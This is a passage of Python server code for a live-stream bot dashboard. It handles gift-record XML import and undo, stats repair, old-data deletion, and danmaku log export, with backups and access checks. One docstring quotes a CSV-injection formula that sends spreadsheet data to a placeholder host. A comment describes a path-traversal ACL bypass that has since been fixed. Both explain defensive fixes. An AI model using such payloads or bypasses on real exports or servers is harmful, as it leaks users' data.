        def _is_overlap_gift(ev) -> bool:
            if not skip_overlap:
                return False
            ts_list = live_idx.get((ev.uid, ev.gift_name, ev.gift_num)) or []
            return any(abs(t - ev.ts) <= 3 for t in ts_list)

        def _is_overlap_guard(g: dict) -> bool:
            if not skip_overlap:
                return False
            return any(uid == g["uid"] and lv == g["guard_level"] and abs(t - g["ts"]) <= 120
                       for uid, lv, t in guard_seen)

        if dry_run:
            # 预检再算一遍"真正会新增多少"（重复导入时这个数字会是 0）
            #
            # 这里有两个坑，都会让预检从"秒级"变成"几十分钟"：
            # 1) dedupe_key 上是**部分索引**（WHERE dedupe_key <> ''）。SQLite 只有在
            #    查询条件本身能推出索引条件时才会用它 —— 只写 `dedupe_key = ?` 会退化成
            #    全表扫描。实测 6 万行的库上 3000 次查找要 23.7 秒，折算 20 万条的预检
            #    要 26 分钟（用户看到的现象就是"点了预检一直不动"）。
            #    加上 `AND dedupe_key <> ''` 后走覆盖索引，快 2700 倍。
            # 2) 逐条往返也慢，按 500 个键一批做 IN 查询。
            pending = [k for ev, k in plan.gifts if not _is_overlap_gift(ev)]
            known: set[str] = set()
            for i in range(0, len(pending), 500):
                chunk = pending[i:i + 500]
                placeholders = ",".join("?" for _ in chunk)
                known.update(r[0] for r in store._conn.execute(
                    f"SELECT dedupe_key FROM gift_events "
                    f"WHERE dedupe_key IN ({placeholders}) AND dedupe_key <> ''",
                    chunk))
            stats["would_insert"] = sum(1 for k in pending if k not in known)
            stats["would_insert_guards"] = sum(
                1 for g in plan.guards if not _is_overlap_guard(g))
            return {"ok": True, "dry_run": True, "stats": stats}

        inserted = 0
        skipped_dup = 0
        skipped_overlap = 0
        _processed = 0
        # 关键：**分批提交**，不要一次事务写到底。
        # 实时链路（房间机器人的 record_gift_event）和我们在同一个库上抢写锁，
        # sqlite 的 busy_timeout 只有 8s —— 一份 20 万条的 XML 如果整体一个事务，
        # 全程独占写锁，实时礼物就会撞上 database is locked 而被丢掉。
        # 分批提交把最长持锁时间压到毫秒级；中途失败也不怕：
        # dedupe_key 保证重新导入同一份文件是幂等的，source 保证撤销仍然整批生效。
        commit_every = 2000
        try:
            for ev, key in plan.gifts:
                _processed += 1
                if _is_overlap_gift(ev):
                    skipped_overlap += 1
                    continue
                if store.record_gift_event(ev, dedupe_key=key, source=source, commit=False):
                    inserted += 1
                else:
                    skipped_dup += 1
                if inserted and inserted % commit_every == 0:
                    store._conn.commit()
        except Exception as exc:  # noqa: BLE001
            # **中途失败必须把「已经写进去多少」告诉用户。**
            # 批次是每 2000 条提交一次的，所以这里很可能已经落了若干条；
            # 以前异常直接往外抛，端点回一句「写入失败：<异常>」，
            # 用户什么都不知道 —— 再点一次导入，看到的却是「新增 0（全部重复）」，
            # 或者干脆又失败一次，永远理不清到底进没进去。
            # 好消息是重导是幂等的（dedupe_key + source），所以要说的正是这一点。
            try:
                store._conn.commit()      # 已经 INSERT 但还没提交的那部分也留下来
            except Exception:  # noqa: BLE001
                pass
            stats.update({
                "inserted": inserted,
                "skipped_duplicate": skipped_dup,
                "skipped_overlap": skipped_overlap,
                "processed": _processed,
                "total": len(plan.gifts),
            })
            return {
                "ok": False,
                "partial": True,
                "stage": "gifts",
                "error": (f"写到第 {_processed}/{len(plan.gifts)} 条礼物时出错：{exc}。"
                          f"已经写入 {inserted} 条（这部分是有效的，不会重复）。"
                          f"修好后再导入同一份文件不会重复计数。"),
                "stats": stats,
            }
        store._conn.commit()

        guards_in = 0
        guards_dup = 0
        try:
            for g in plan.guards:
                if _is_overlap_guard(g):
                    continue
                # record_guard_event 走 UPSERT：命中已有 (uid, start_time) 时也只 rowcount=1，
                # 所以先查一次，才能把"新增"和"已存在"分开报给用户。
                # 同样要带 `AND start_time > 0`：索引是部分索引（WHERE start_time > 0），
                # 少了这个条件 SQLite 用不上它，每条都是全表扫描（和预检那里同一个坑）。
                # 顺带也是语义对齐：start_time=0 的行本来就不参与 UPSERT 去重。
                exists = store._conn.execute(
                    "SELECT 1 FROM guard_events WHERE uid = ? AND start_time = ? "
                    "AND start_time > 0 LIMIT 1",
                    (g["uid"], g["start_time"])).fetchone()
                if exists:
                    guards_dup += 1
                    continue
                # 一条条写但不单独提交：中途失败时整批上舰回滚，不会留下半套记录
                if store.record_guard_event(commit=False, **g):
                    guards_in += 1
        except Exception as exc:  # noqa: BLE001
            # 上舰这一段是**整批一个事务**（中途失败全回滚，不留半套记录）。
            # 但礼物那一段已经提交了，所以必须告诉用户「礼物进去了、上舰没进」，
            # 而不是一句干巴巴的「写入失败」让他不知道该不该重导。
            stats.update({
                "inserted": inserted,
                "skipped_duplicate": skipped_dup,
                "skipped_overlap": skipped_overlap,
                "guards_inserted": 0,
                "guards_duplicate": guards_dup,
            })
            return {
                "ok": False,
                "partial": True,
                "stage": "guards",
                "error": (f"礼物已写入 {inserted} 条（有效，不会重复），"
                          f"但写入大航海记录时出错：{exc}。"
                          f"上舰这一批整体回滚了，同一条也不会重复。"),
                "stats": stats,
            }
        store._conn.commit()

        stats.update({
            "inserted": inserted,
            "skipped_duplicate": skipped_dup,
            "skipped_overlap": skipped_overlap,
            "guards_inserted": guards_in,
            "guards_duplicate": guards_dup,
        })
        logger.info("import xml: file=%s gifts=%d dup=%d guards=%d/%d",
                    safe_name, inserted, skipped_dup, guards_in, guards_dup)
        return {"ok": True, "dry_run": False, "stats": stats}
    finally:
        try:
            store._conn.close()
        except Exception:
            pass


@app.post("/api/rooms/{room_id}/import/danmaku-xml")
async def api_import_danmaku_xml(room_id: str, request: Request):
    """从录播弹幕 XML 补历史礼物 / 上舰数据。

    body 直接是 XML 文件内容（不走 multipart，省掉 python-multipart 依赖）。
    查询参数：
      dry_run=1       只预检，不写库
      skip_overlap=1  与已实时记录的事件重合（±3 秒）时跳过，避免重复计数
    """
    from app.config import get_room_path
    from app.danmaku_xml import MAX_XML_BYTES

    _, role, _ = _get_current_role(request)
    if role != "admin":
        return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

    room_dir = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR)
    if not (room_dir / "config.yaml").exists():
        return JSONResponse({"error": "房间不存在"}, status_code=404)

    # 先看 Content-Length 再读 body：直接把整个文件读进内存，超大文件会把内存吃光
    declared = _safe_int(request.headers.get("content-length"))
    if declared and declared > MAX_XML_BYTES:
        # 必须 413 而不是 200：`200 + {"ok": false}` 让任何用 `res.ok` 判断的
        # 调用方（脚本 / 以后重构的前端）把「文件太大」当成导入成功。
        return JSONResponse({"ok": False, "error": f"文件太大（{declared / 1048576:.1f} MB），"
                                                  f"上限 {MAX_XML_BYTES // 1048576} MB"},
                            status_code=413)
    raw = await request.body()
    if not raw:
        return JSONResponse({"error": "没有收到文件内容"}, status_code=400)
    if len(raw) > MAX_XML_BYTES:
        return JSONResponse({"ok": False, "error": f"文件太大（{len(raw) / 1048576:.1f} MB），"
                                                  f"上限 {MAX_XML_BYTES // 1048576} MB"},
                            status_code=413)

    filename = (request.headers.get("X-Filename") or "").strip()
    # 文件名必须能带中文。HTTP 头只能放 ISO-8859-1，浏览器 fetch 遇到中文头值会直接抛
    # TypeError（"Cannot convert argument to a ByteString"）—— 请求根本发不出去，
    # 用户看到的是"导入失败: Cannot convert argument..."。所以前端发送前
    # encodeURIComponent，这里解开；ASCII 文件名编码后不变，老客户端/脚本也照旧可用。
    if "%" in filename:
        filename = unquote(filename)
    filename = Path(filename).name or "danmaku.xml"
    # source 会写进数据库并用于撤销，做个长度与字符收敛。
    # `#` 要去掉：source 用 `xml:名字#摘要` 的形式，名字里带 # 会把摘要切错位置。
    safe_name = "".join(ch for ch in filename if ch.isprintable()).replace("#", "_")[:120]
    # 关键：同名文件必须能分开。用户很容易把不同场次都叫 danmaku.xml，
    # 只按文件名当批次的话，撤销一个批次会把另一批的数据一起删掉。
    # 内容摘要进 source 就天然隔离；同一份文件重复导入仍是同一个批次。
    digest = hashlib.sha1(raw).hexdigest()[:8]
    source = f"xml:{safe_name}#{digest}"

    if not _GIFT_PRICE_CACHE:
        try:
            await asyncio.wait_for(_build_gift_cache(), timeout=12)
        except Exception:
            pass
    price_map = dict(_GIFT_PRICE_CACHE) or _load_gift_prices_from_disk()

    dry_run = request.query_params.get("dry_run") in ("1", "true", "yes")
    skip_overlap = request.query_params.get("skip_overlap") in ("1", "true", "yes")

    try:
        result = await asyncio.to_thread(
            _import_xml_blocking, room_id, str(_room_db_path(room_id)), raw, safe_name,
            source, price_map, dry_run, skip_overlap)
    except Exception as exc:
        logger.warning("import xml failed: %s", exc)
        return JSONResponse({"ok": False, "error": f"写入失败：{exc}"}, status_code=500)
    if result.get("ok") and not dry_run:
        logger.info("import xml done: room=%s file=%s", room_id, safe_name)
    if not result.get("ok"):
        # 解析失败、文件里没有可用事件 —— 都是「你给的文件不能用」，
        # 是客户端错误。以前一律 200 + {"ok": false}，前端靠读 body 判断，
        # 但任何用 HTTP 状态判断的调用方都会把它当成功。
        #
        # **但「写了一半失败」不是客户端错误**：那是库锁/磁盘满/数据异常，
        # 而且已经写进去一部分了，必须回 5xx（让调用方知道要处理），
        # 同时把 inserted 带出去，用户才知道到底进了多少。
        status = 500 if result.get("partial") else 422
        return JSONResponse(result, status_code=status)
    return result



@app.get("/api/rooms/{room_id}/imports")
async def api_list_imports(room_id: str, request: Request):
    """已导入的历史数据批次（可撤销）。"""
    from app.storage import StatsStore

    _, role, _ = _get_current_role(request)
    if role != "admin":
        return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return {"imports": []}

    def _run() -> dict:
        # 连接必须在线程里建（sqlite3 绑定创建它的线程），详见 api_stats_check
        store = StatsStore(str(db_path))
        try:
            return {"imports": store.list_import_sources()}
        finally:
            try:
                store._conn.close()
            except Exception:  # noqa: BLE001
                pass

    # 导入批次可能有十几万行，GROUP BY 在事件循环里跑会冻住所有房间的机器人
    return await asyncio.to_thread(_run)


@app.delete("/api/rooms/{room_id}/imports")
async def api_delete_import(room_id: str, request: Request):
    """撤销一次导入：删掉该批次写入的礼物与上舰记录，并把月度聚合扣回去。"""
    from app.storage import StatsStore

    _, role, _ = _get_current_role(request)
    if role != "admin":
        return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

    source = request.query_params.get("source", "").strip()
    if not source.startswith("xml:"):
        return JSONResponse({"error": "source 不合法"}, status_code=400)
    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return {"ok": False, "error": "数据库不存在"}

    def _run() -> dict:
        # 撤销一次导入要 SELECT 整批 + DELETE + 回退聚合（BEGIN IMMEDIATE 全程持写锁），
        # 大文件导入后撤销是秒级的；在事件循环里跑等于让所有机器人一起哑。
        store = StatsStore(str(db_path))
        try:
            # 撤销导入 = 一次删掉整批历史数据，和「删除旧数据」一样不可恢复。
            # 用户点错一次（列表里两批文件名很像）就没了，所以先备份。
            backup = store.backup_before_destructive(f"undo_{source}")
            result = store.delete_gift_events_by_source(source)
            if backup:
                result["backup_path"] = str(backup)
            return result
        finally:
            try:
                store._conn.close()
            except Exception:  # noqa: BLE001
                pass

    result = await asyncio.to_thread(_run)
    logger.info("undo import: room=%s source=%s deleted=%s guards=%s backup=%s",
                room_id, source, result["deleted"], result["guard_deleted"],
                result.get("backup_path") or "-")
    return {"ok": True, **result}


@app.get("/api/rooms/{room_id}/stats_check")
async def api_stats_check(room_id: str, request: Request):
    """统计自检：比对礼物明细与月度聚合，找出对不上的月份/用户。

    聚合是增量累加的，历史上只要有一次「写了明细没写聚合」，之后就一直偏。
    这里只读不改，给管理员一个「到底准不准」的答案。
    """
    from app.storage import StatsStore

    _, role, _ = _get_current_role(request)
    if role != "admin":
        return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return {"ok": True, "gift_mismatch_count": 0, "blindbox_mismatch_count": 0,
                "gift_mismatch": [], "blindbox_mismatch": [], "months": [],
                "empty": True}

    def _run() -> dict:
        # 连接必须在线程里创建：sqlite3 连接绑定创建它的线程，
        # 在事件循环里建、丢给 to_thread 用会抛 ProgrammingError。
        store = StatsStore(str(db_path))
        try:
            return store.consistency_report()
        finally:
            try:
                store._conn.close()
            except Exception:
                pass

    return await asyncio.to_thread(_run)


@app.post("/api/rooms/{room_id}/stats_repair")
async def api_stats_repair(room_id: str, request: Request):
    """按明细重算月度聚合（修复历史偏差）。

    只重算「还有明细」的月份：明细已被保留期清掉的月份原样保留，
    不会被按空明细抹成 0。
    """
    from app.storage import StatsStore

    _, role, _ = _get_current_role(request)
    if role != "admin":
        return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return {"ok": False, "error": "数据库不存在"}

    def _run() -> dict:
        store = StatsStore(str(db_path))
        try:
            # 重算会覆盖所有月份的聚合。虽然它是从明细推出来的（理论上可重算），
            # 但一旦重算逻辑本身有 bug，旧值就没了 —— 留一份备份很便宜。
            store.backup_before_destructive("stats_repair")
            out = store.repair_stats()
            # 顺手把**修完之后的**偏差摘要带回去：房间可能是**停着的**
            # （没有机器人在跑），此时 `stats_recheck` 标记没人消费，
            # 卡片上的「统计汇总与明细不一致」会永远挂着 —— 用户会以为没修好。
            try:
                out["after_summary"] = store.stats_drift_summary()
            except Exception:  # noqa: BLE001
                out["after_summary"] = None
            return out
        finally:
            try:
                store._conn.close()
            except Exception:
                pass

    result = await asyncio.to_thread(_run)
    logger.info("stats repair: room=%s months=%s before_ok=%s after_ok=%s",
                room_id, result.get("rebuilt_months"),
                (result.get("before") or {}).get("ok"),
                (result.get("after") or {}).get("ok"))
    # 让机器人**重算**它的偏差摘要：`_stats_drift_cache` 里还是修之前的值，
    # 不清掉的话房间卡片会一直挂着「汇总与明细不一致」，用户以为没修好。
    # 用标记文件而不是直接改内存：机器人可能在不同进程（子进程模式）。
    try:
        marker = _room_data_file(room_id, "stats_recheck")
        marker.parent.mkdir(parents=True, exist_ok=True)
        # 用原子写：`ident_traversal` 的门禁禁止在 server.py 里出现裸
        # `.write_text(`（半截文件比没有文件更坏）。这个标记文件虽然只有几字节、
        # 写坏了也只是「不重算一次」，但纪律要一致。
        atomic_write_text(marker, str(int(time.time())))
    except Exception as exc:  # noqa: BLE001
        logger.debug("写 stats_recheck 标记失败（不影响修复结果）：%s", exc)

    # **直接改心跳里的 `stats_drift`**：房间停着的时候不会有机器人来消费上面的
    # 标记，卡片就会一直挂着「汇总与明细不一致」，用户以为修复没生效。
    # 这里把刚算出来的结果写进去（只动这一个字段，其它字段原样保留）。
    try:
        after = result.get("after_summary")
        hb_path = _room_data_file(room_id, "bot_status.json")
        if isinstance(after, dict) and hb_path.exists():
            hb = json.loads(hb_path.read_text(encoding="utf-8"))
            if isinstance(hb, dict):
                hb["stats_drift"] = after
                atomic_write_text(hb_path, json.dumps(hb, ensure_ascii=False))
    except Exception as exc:  # noqa: BLE001
        logger.debug("回写心跳 stats_drift 失败（不影响修复结果）：%s", exc)
    return {"ok": True, **result}


def _delete_old_blocking(db_path: Path, date_str: str, data_type: str) -> dict:
    """api_room_delete_old 的同步实现（**必须**在线程里跑）。

    DELETE + 重算月度聚合在大库上是秒级的；同步跑会冻住整个事件循环，
    exe 模式下所有房间的机器人一起哑（用户会以为「删数据把机器人删坏了」）。
    """
    # ── 先备份 ──
    # 「删除旧数据」是不可恢复的：用户选错日期一次，几年的礼物记录就没了。
    # 备份用 SQLite 的 backup()（一致性快照），比 copy2 安全。
    backup_path = ""
    try:
        from app.storage import StatsStore  # noqa: PLC0415
        _st = StatsStore(str(db_path))
        try:
            got = _st.backup_before_destructive(f"delete_old_{data_type}")
        finally:
            try:
                _st._conn.close()
            except Exception:  # noqa: BLE001
                pass
        if got:
            backup_path = str(got)
    except Exception as exc:  # noqa: BLE001
        logger.warning("删除前备份失败（继续执行）：%s", exc)

    conn = _connect(db_path)
    cur = conn.cursor()
    result: dict[str, int] = {"deleted_gifts": 0, "deleted_danmaku": 0}
    affected_months: list[str] = []
    # 截止点：所选日期当天 00:00（严格早于这一天）。
    # 礼物、上舰、弹幕三处必须用**同一个**截止点，以前弹幕那行还单独写了一遍
    # `day_range(...)[1] + 1`，改一处漏一处就会让「礼物删到 X 之前、弹幕删到 X 当天」。
    cutoff_ts = tzutil.day_range(date_str, tzutil.tz_for_db_path(db_path))[0]
    if data_type in ("gift", "all"):
        # 以前这里用的是 UTC 日期（date(ts,'unixepoch')），而弹幕用的是 localtime，
        # 在东八区会差 8 小时：删「某日之前」时把当天凌晨到早上 8 点的数据一起删掉。
        # 统一按配置时区算截止时间戳。
        #
        # 截止点必须是**所选日期当天 00:00**，不能是 23:59:59（更不能用 +1 的次日 00:00）：
        # 界面写的是「确定删除 X 之前的所有记录」，用户以为 X 当天保留。
        # 以前用 `day_range(date_str)[1] + 1`，等于把 X 当天整天也删了 ——
        # 用户想清理 5 月的数据、选了 6 月 1 日，结果 6 月 1 日的礼物/上舰也一起没了。
        # （旧 `/api/delete_old` 和 `StatsStore.delete_events_before` 都是严格早于，
        #  只有这里多删一天，口径本来就不一致。）
        # 受影响月份必须在删之前取，删完就查不到了
        affected_months = [r[0] for r in cur.execute(
            "SELECT DISTINCT month FROM gift_events WHERE ts < ?", (cutoff_ts,)).fetchall()]
        cur.execute("DELETE FROM gift_events WHERE ts < ?", (cutoff_ts,))
        result["deleted_gifts"] = cur.rowcount
        # 上舰记录属于同一类统计，必须一起删：漏了它会让「删除旧数据」之后
        # 大航海页面上还留着几年前的记录（而礼物已经没了），看起来像没删干净。
        # 老库可能还没有这张表，先看 sqlite_master。
        has_guard_tbl = cur.execute(
            "SELECT 1 FROM sqlite_master WHERE type='table' AND name='guard_events'"
        ).fetchone()
        if has_guard_tbl:
            cur.execute("DELETE FROM guard_events WHERE ts < ?", (cutoff_ts,))
            result["deleted_guards"] = cur.rowcount
    if data_type in ("danmaku", "all"):
        cur.execute("DELETE FROM danmaku_log WHERE ts < ?", (cutoff_ts,))
        result["deleted_danmaku"] = cur.rowcount
    conn.commit()
    conn.close()
    # 聚合是增量累加的：按日期删掉部分明细后必须重算，否则汇总会一直比明细大。
    # 先取会受影响的月份（被删掉的那些行的月份），再重算这几个月的聚合。
    if result["deleted_gifts"]:
        try:
            from app.storage import StatsStore
            store = StatsStore(str(db_path))
            try:
                store.rebuild_monthly_stats(affected_months)
            finally:
                store._conn.close()
        except Exception as exc:
            logger.warning("rebuild monthly stats failed: %s", exc)
        _clean_orphan_monthly_stats(db_path)
    if backup_path:
        result["backup_path"] = backup_path
    return result


@app.post("/api/rooms/{room_id}/delete_old")
async def api_room_delete_old(room_id: str, request: Request):
    """删除指定房间的旧数据. data_type: 'gift' | 'danmaku' | 'all'."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    date_str = body.get("date", "")
    data_type = body.get("type", "gift")
    if not date_str:
        return JSONResponse({"error": "请选择日期"}, status_code=400)

    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return {"deleted_gifts": 0, "deleted_danmaku": 0}

    try:
        # 删除 + 重算聚合放线程（见函数注释）
        return await asyncio.to_thread(_delete_old_blocking, db_path, date_str, data_type)
    except Exception as exc:
        return _error_response(exc)


def _clean_orphan_monthly_stats(db_path: Path) -> None:
    """删除已无 gift_events 数据的月度汇总行."""
    conn = None
    try:
        conn = _connect(db_path)
        cur = conn.cursor()
        cur.execute("DELETE FROM monthly_blindbox_stats WHERE month NOT IN "
            "(SELECT DISTINCT month FROM gift_events WHERE event_type = 'SEND_GIFT')")
        cur.execute("DELETE FROM monthly_gift_stats WHERE month NOT IN "
            "(SELECT DISTINCT month FROM gift_events WHERE event_type = 'SEND_GIFT')")
        conn.commit()
    except Exception:  # noqa: BLE001
        pass
    finally:
        # 失败路径也要关：Windows 上泄漏的 sqlite 句柄会锁住库文件
        if conn is not None:
            try:
                conn.close()
            except Exception:  # noqa: BLE001
                pass


# ══════════════════════════════════════════════════════════════
#  Danmaku Log API
# ══════════════════════════════════════════════════════════════


# ── 弹幕链路：同步实现 ──────────────────────────────────────────
# 这一组**必须**放线程里跑。exe（冻结）模式下 WebUI 和所有房间机器人共用同一个
# 事件循环，而这些操作全是整表级的：
#   10 万行实测：取日期 178ms、导出（取数 89ms + CSV 构建 215ms）= 305ms、
#   单日过滤 13.7ms（没有 ts 索引时是整表扫）。
# 以前这四个端点直接在 async 函数里 `StatsStore(...)`，点一次「导出弹幕」
# 所有机器人一起卡 300ms —— 和第九轮修的 overlay 接口是同一类问题，
# 只是那次的检查脚本用的是硬编码端点名单，弹幕链路一条都没被覆盖。


def _danmaku_log_blocking(db_path: Path, limit: int, offset: int,
                          date_from: str, date_to: str, asc: bool,
                          ranges: list[tuple[int, int]] | None = None) -> dict:
    """弹幕分页 + 总数（同步，调用方必须 to_thread）。"""
    from app.storage import StatsStore  # noqa: PLC0415

    store = StatsStore(str(db_path))
    try:
        rows = store.get_danmaku_log(limit=limit, offset=offset, date_from=date_from,
                                     date_to=date_to, asc=asc, ranges=ranges)
        total = store.get_danmaku_log_count(date_from=date_from, date_to=date_to,
                                            ranges=ranges)
        return {"rows": rows, "total": total}
    finally:
        try:
            store.close()
        except Exception:  # noqa: BLE001
            pass


def _danmaku_dates_blocking(db_path: Path) -> list[str]:
    """有弹幕记录的日期列表（同步，调用方必须 to_thread）。"""
    from app.storage import StatsStore  # noqa: PLC0415

    store = StatsStore(str(db_path))
    try:
        return store.get_danmaku_dates()
    finally:
        try:
            store.close()
        except Exception:  # noqa: BLE001
            pass


def _csv_cell(value: Any) -> Any:
    """防 CSV 公式注入：以 `= + - @` 或制表/回车开头的单元格，Excel 会当公式执行。

    昵称和弹幕内容是**观众可控**的。有人把昵称改成
    `=HYPERLINK("http://x/?d="&A1,"点我")`，主播导出 CSV 用 Excel 打开时
    就会被当成公式（点一下就把本机数据带出去）。这类攻击叫 CSV injection，
    修法就是给这类单元格加一个前导单引号 —— Excel 会当成纯文本，肉眼几乎看不出。
    数字（int/float）原样放行，避免把负数的 `-` 也当成注入。
    """
    if isinstance(value, (int, float)) and not isinstance(value, bool):
        return value
    text = "" if value is None else str(value)
    if text and text[0] in ("=", "+", "-", "@", "\t", "\r"):
        return "'" + text
    return text


#: 弹幕导出的 CSV 分块行数。CSV 拼接是纯 Python，一次性拼 2 万行实测让事件循环
#: 停顿 77ms；按 2000 行一块、每块之间 `await asyncio.sleep(0)`，最长停顿降到个位数。
_DANMAKU_EXPORT_CHUNK = 2000
#: 弹幕导出一次最多导多少行（和原来的 `limit=1_000_000` 同量级，防止内存被撑爆）。
_DANMAKU_EXPORT_MAX_ROWS = 1_000_000


def _danmaku_fetch_page(db_path: Path, date_from: str, date_to: str,
                        asc: bool,
                        ranges: list[tuple[int, int]] | None,
                        offset: int, page: int) -> list[tuple]:
    """按 id 顺序取一页弹幕（同步，调用方必须 to_thread）。

    **不用 `StatsStore`**：它的构造要跑建表/迁移，实测 2.88ms/次；分页取 1 万条
    要 10 次就是 30ms 白花。这里直接用 `_connect`（0.29ms/次）+ 与 storage
    完全相同的日期过滤口径（复用 `_ranges_where` / `_date_range_where`）。

    **返回元组而不是 dict**：`get_danmaku_log` 会为每行建一个 dict，2 万行是
    22ms 连续的纯 Python（GIL 一直被占），这正是导出时循环停顿的来源。
    """
    from app.storage import _date_range_where, _ranges_where  # noqa: PLC0415

    tz = tzutil.tz_for_db_path(db_path)
    where, params = (_ranges_where(ranges) if ranges
                     else _date_range_where(date_from, date_to, tz))
    order = "ASC" if asc else "DESC"
    conn = _connect(db_path)
    try:
        return conn.execute(
            f"SELECT ts, uname, uid, content FROM danmaku_log{where} "
            f"ORDER BY id {order} LIMIT ? OFFSET ?",
            [*params, max(1, int(page)), max(0, int(offset))],
        ).fetchall()
    finally:
        try:
            conn.close()
        except Exception:  # noqa: BLE001
            pass


def _danmaku_csv_block(rows: list[tuple], tz) -> str:
    """把一批行拼成 CSV 片段（同步，纯 Python —— 必须切小块丢线程）。

    `rows` 是 `(ts, uname, uid, content)` 元组。
    """
    import csv
    import io

    buf = io.StringIO()
    w = csv.writer(buf)
    for r in rows:
        ts = (datetime.datetime.fromtimestamp(r[0], tz)
              .strftime("%Y-%m-%d %H:%M:%S")) if r[0] else ""
        w.writerow([ts, _csv_cell(r[1]), _csv_cell(r[2]), _csv_cell(r[3])])
    return buf.getvalue()


def _danmaku_export_blocking(db_path: Path, date_from: str, date_to: str,
                             asc: bool,
                             ranges: list[tuple[int, int]] | None = None) -> str:
    """导出弹幕为 CSV 文本（同步，调用方必须 to_thread）。

    导出必须拿全量：分页接口的 1000 条上限是防拖库的，套到导出上就是
    「点了导出全部，CSV 里只有前 1000 条」—— 用户看不出来，因为文件本身没错。
    """
    import csv
    import io

    from app.storage import StatsStore  # noqa: PLC0415

    store = StatsStore(str(db_path))
    try:
        rows = store.get_danmaku_log(limit=1_000_000, offset=0, date_from=date_from,
                                     date_to=date_to, asc=asc, cap=1_000_000,
                                     ranges=ranges)
    finally:
        try:
            store.close()
        except Exception:  # noqa: BLE001
            pass
    buf = io.StringIO()
    # **必须写 UTF-8 BOM**。Excel（Windows 上双击打开 CSV 的默认程序）在没有 BOM 时
    # 按系统 ANSI 代码页（简中 = GBK）解释文件，于是「时间 / 用户 / 昵称」全是乱码 ——
    # 用户看到的是「导出的表格打开是乱码」，而我们这边怎么看都是正常的 UTF-8。
    # BOM 让 Excel 认出 UTF-8；其它工具（Numbers / LibreOffice / pandas）也会自动跳过它。
    buf.write("\ufeff")
    w = csv.writer(buf)
    w.writerow(["时间", "用户", "UID", "内容"])
    # 时间按**这个房间**的时区呈现：进程全局时区会被同进程里另一个房间覆盖
    # （exe 下所有房间共用一个进程），否则导出的时间和界面上看到的差几个小时。
    tz = tzutil.tz_for_db_path(db_path) or tzutil.get_tz()
    for r in rows:
        ts = (datetime.datetime.fromtimestamp(r["ts"], tz)
              .strftime("%Y-%m-%d %H:%M:%S")) if r.get("ts") else ""
        w.writerow([ts, _csv_cell(r.get("uname", "")), _csv_cell(r.get("uid", "")),
                    _csv_cell(r.get("content", ""))])
    return buf.getvalue()


def _danmaku_clear_blocking(db_path: Path, date_from: str, date_to: str,
                            ranges: list[tuple[int, int]] | None = None) -> dict:
    """按日期范围删除弹幕（同步，调用方必须 to_thread）。

    删之前**先备份**：界面上写着「此操作不可恢复」，而一旦带了备份，
    用户真的点错日期也还能捞回来（`data/backups/`，和其它破坏性操作一致）。
    """
    from app.storage import StatsStore  # noqa: PLC0415

    store = StatsStore(str(db_path))
    backup_path = ""
    try:
        try:
            got = store.backup_before_destructive("danmaku_clear")
            if got:
                backup_path = str(got)
        except Exception as exc:  # noqa: BLE001
            logger.warning("清空弹幕前备份失败（继续执行）：%s", exc)
        deleted = store.clear_danmaku_log(date_from=date_from, date_to=date_to,
                                         ranges=ranges)
        return {"deleted": deleted, "backup_path": backup_path}
    finally:
        try:
            store.close()
        except Exception:  # noqa: BLE001
            pass


@app.get("/api/danmaku_log")
async def api_get_danmaku_log(request: Request, room_id: str = "", limit: int = 50,
                              offset: int = 0, date_from: str = "", date_to: str = "",
                              asc: int = 1, dates: str = ""):
    """弹幕记录（按房间）。

    `room_id` 是**查询参数**，不在路径里 —— 中间件的房间 ACL 只看路径，
    所以这里必须自己判。实测过：一个 `allowed_rooms` 只有 A 的主播账号，
    `GET /api/danmaku_log?room_id=B` 能读到 B 房间的完整弹幕
    （`../rooms/B` 这种穿越也通）。非管理员只允许查自己名下的房间，
    管理员省略 room_id 时仍然读全局库。
    """
    if room_id and not _valid_ident(room_id):
        return JSONResponse({"error": "房间号不合法"}, status_code=400)
    _, role, allowed = _get_current_role(request)
    if role != "admin":
        if not room_id or room_id not in set(allowed or []):
            logger.warning("ACL deny: 查询参数 room_id=%r 不在本人房间列表 %s 内",
                           room_id, allowed)
            return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)
    try:
        db_path = _room_db_path(room_id) if room_id else Path(_DB_PATH)
        if not db_path.exists():
            return {"rows": [], "total": 0}
        return await asyncio.to_thread(
            _danmaku_log_blocking, db_path, limit, offset, date_from, date_to, bool(asc),
            _parse_dates_param(dates, _room_tz(room_id)))
    except Exception as exc:  # noqa: BLE001
        logger.exception("danmaku_log get failed")
        return _error_response(exc)


@app.get("/api/rooms/{room_id}/danmaku/dates")
async def api_room_danmaku_dates(room_id: str):
    """返回有弹幕记录的日期列表。"""
    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return []
    try:
        return await asyncio.to_thread(_danmaku_dates_blocking, db_path)
    except Exception as exc:  # noqa: BLE001
        logger.warning("room %s danmaku dates failed: %s", room_id, exc, exc_info=True)
        return _error_response(exc, "读取弹幕日期失败：")


@app.get("/api/rooms/{room_id}/danmaku/export")
async def api_room_danmaku_export_dates(room_id: str, date_from: str = "",
                                        date_to: str = "", asc: int = 1,
                                        dates: str = ""):
    """按日期导出弹幕为 CSV（`dates=` 支持多选的非连续日期）。"""
    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return JSONResponse({"error": "没有数据"}, status_code=404)
    try:
        ranges = _parse_dates_param(dates, _room_tz(room_id))
        # 分块拼 CSV：**一次拼完 2 万行会让事件循环停 77ms**（纯 Python 抢 GIL），
        # 而 exe 下所有房间的机器人共用这个循环 —— 用户的感觉是「点导出，机器人
        # 卡一下不说话」。取数按页丢线程（每页都是 C 侧 fetchall + 少量元组），
        # 拼接按 `_DANMAKU_EXPORT_CHUNK` 切块，块之间 `sleep(0)` 把循环还回去。
        tz = tzutil.tz_for_db_path(db_path) or tzutil.get_tz()
        import csv as _csv     # 只为了写表头
